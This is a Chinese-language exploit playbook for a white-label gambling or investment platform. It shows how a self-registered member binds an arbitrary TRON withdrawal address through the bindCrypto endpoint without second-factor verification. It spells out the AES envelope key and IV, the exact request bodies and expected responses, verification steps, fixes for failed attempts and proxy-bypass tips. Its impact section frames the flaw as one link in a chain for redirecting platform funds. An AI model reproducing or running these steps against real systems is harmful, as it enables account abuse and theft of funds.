# 白标资金盘出金地址绑定无二次验证（bindCrypto）

## 0. 前提
- 目标为 WG-lobby 系白标资金盘：`/hall/api/*` 网关、`siteCode` 区分租户、请求/响应 AES-128-CBC 信封、前端 rolldown/Vite。
- 该租户存在可自助注册的会员面（实测 register%0a 免验证码，注册即得 `account_type=2` 会员与 `session_key`）。
- 已持有会话：
  - `token: <session_key>`
  - `x-object-id: {"uid":"<uid>"}`
  - `device: <uuid>`
  - `x-version: 9`
  - `siteCode: <租户号>`、`currency: USDT`
- 信封：`AES-128-CBC`，`key = md5(session_key + uid)[:16]`，`IV = 5421698523412578`，明文 JSON → base64；头 `x-data-mode: chipher`。
- 已设置提现密码（提现密码也可先经免二次验证的接口设置）。
- **代理陷阱**：本机有系统代理时 requests 必须 `trust_env=False`、curl 必须 `--noproxy '*'`，否则拿到代理页造成假 200。

## 1. 确认会话与提现密码状态
```
POST /hall/api/member/user/security/status
headers: siteCode, currency, token, x-object-id, device, x-version:9, x-data-mode:chipher
body: <envelope({})>
```
阳性：`{"code":1,"data":{"withdrawPass":{"verifyMethods":{"loginPass":1}}}}`

## 2. 换取出金绑定用的 withdrawalUUID
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body: <envelope({"withdrawalPassword":"<WITHDRAW_PASS>"})>
```
阳性：`{"code":1,"data":{"key":"<UUID>"}}`

## 3. 绑定自有 TRON 地址（核心）
```
POST /hall/api/finance/certify/bindCrypto
body: <envelope({
  "name": "<ACCOUNT_NAME>",
  "coinType": "USDT",
  "protocol": "TRC-20",
  "address": "<YOUR_TRON_ADDRESS>",
  "submit": true,
  "twoStepVerifyInfo": null,
  "withdrawalUUID": "<UUID>"
})>
```
阳性回显（约 684B）：
```json
{"code":1,"msg":"返回成功","data":{
  "id":<BIND_ID>,"name":"<ACCOUNT_NAME>","bankName":"USDT","default":1,
  "account":"<YOUR_TRON_ADDRESS>","typeId":4,"accountType":6,
  "withdrawTypeName":"USDT-Trc20"}}
```
判据：`code=1` 且 `data.id` 有值、`data.account` 等于提交地址。`twoStepVerifyInfo:null` 被接受即证明无二次验证、无 KYC、无地址归属校验。

## 4. 回读与反证
```
POST /hall/api/finance/certify/withdrawAccountInfo
body: <envelope({})>
→ {"code":1,"data":{"accounts":[{"id":"<BIND_ID>","account":"<YOUR_TRON_ADDRESS>"}]}}
```
用**同一请求体重发** bindCrypto：
```
→ {"code":0,"errorCode":41050,"msg":"The withdrawal account has been previously linked"}
```
这条“已绑定”报错本身就是**已持久化**的证据。

## 5. 推进到出金最后一道门
```
POST /hall/api/finance/certify/cashV3
body: <envelope({
  "money":"1","id":"0","isWallet":false,"passwd":"<WITHDRAW_PASS>",
  "twoStepVerifyInfo":null,"withdrawResetBonus":2,"authVerify":{},
  "withdrawToRechargeType":true})>
→ {"code":0,"errorCode":41050,"msg":"User withdrawal funds insufficient"}
```
含义：收款目的地环节已打通，唯一剩余门是账户可用余额。

## 6. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 4105100 `Withdrawal method not enabled for linking` | 打到了 legacy `/certify/bindWithdrawAccount`（formBody/twoStepVerifyInfo/withdrawMethodId/withdrawPassword）。它只是旧表单 handler，**不代表方法关闭**；改打 `bindCrypto` |
| 41050 `Parameter error` | 键形态不对。正确契约是 `{name,coinType,protocol,address}`，不是 `account/accountType/subTypeExtend` |
| 1001 / 未登录 | 信封 key 错（必须 md5(session_key+uid)[:16]）、uid 与 x-object-id 不一致、x-version 缺失 |
| 41050 `previously linked` | 已绑定成功；要换地址先找解绑/新增接口，或换新会员 |
| cashV3 余额不足 | 绑定链路本身已成功，需要先有余额（充值/其它环节）才能走到真实出金 |
| 假 200 / 代理页 | 未绕系统代理；`trust_env=False` + `--noproxy '*'` |

## 7. 静态契约来源（找参数用）
前端 chunk 形如 `theme-0__WithdrawAccountsIndex.<hash>.js`：
- crypto 模板对象 `c = {name, coinType, protocol, address}`
- 提交时拼 `twoStepVerifyInfo` + `submit`，调用
  `Ppe = (e,t) => Y.request({url:"/api/finance/certify/bindCrypto", data:{...e, withdrawalUUID:t}})`

## 8. 影响
出金地址 = 平台资金离开链上的最终收款目的地。该环节无二次验证即可被任意自注册会员改写，等价于“谁拿到可提现余额，钱就打到谁的钱包”；若配合后台/越权拿到余额，即完成资金收割链。